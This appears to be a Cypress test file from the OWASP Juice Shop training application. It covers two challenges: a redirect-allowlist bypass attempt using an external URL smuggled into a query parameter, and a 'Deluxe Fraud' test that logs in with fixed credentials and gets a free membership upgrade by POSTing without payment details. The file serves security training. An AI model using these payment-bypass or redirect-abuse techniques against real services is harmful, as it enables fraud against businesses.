describe('/#/deluxe-membership', () => {
  describe('challenge "svgInjection"', () => {
    it('should not be possible to abuse the redirect-endpoint to load an external image', () => {
      cy.visit('/redirect?to=https://placecats.com/g/200/100?x=https://github.com/juice-shop/juice-shop', {
        failOnStatusCode: false
      })
      cy.contains('Unrecognized target URL for redirect: https://placecats.com/g/200/100?x=https://github.com/juice-shop/juice-shop')
    })
  })

  describe('challenge "freeDeluxe"', () => {
    it('should upgrade to deluxe for free by making a post request to /rest/deluxe-membership by setting the paymentMode parameter to null', () => {
      cy.login({
        email: 'jim',
        password: 'ncc-1701'
      })
      cy.visit('/#/')
      cy.getCookie('token').then((token) => {
        cy.request({
          url: '/rest/deluxe-membership',
          method: 'POST',
          headers: { Authorization: `Bearer ${token?.value}` }
        }).then((response) => {
          expect(response.body.status).contains('success')
        })
      })
      cy.expectChallengeSolved({ challenge: 'Deluxe Fraud' })
    })
  })
})
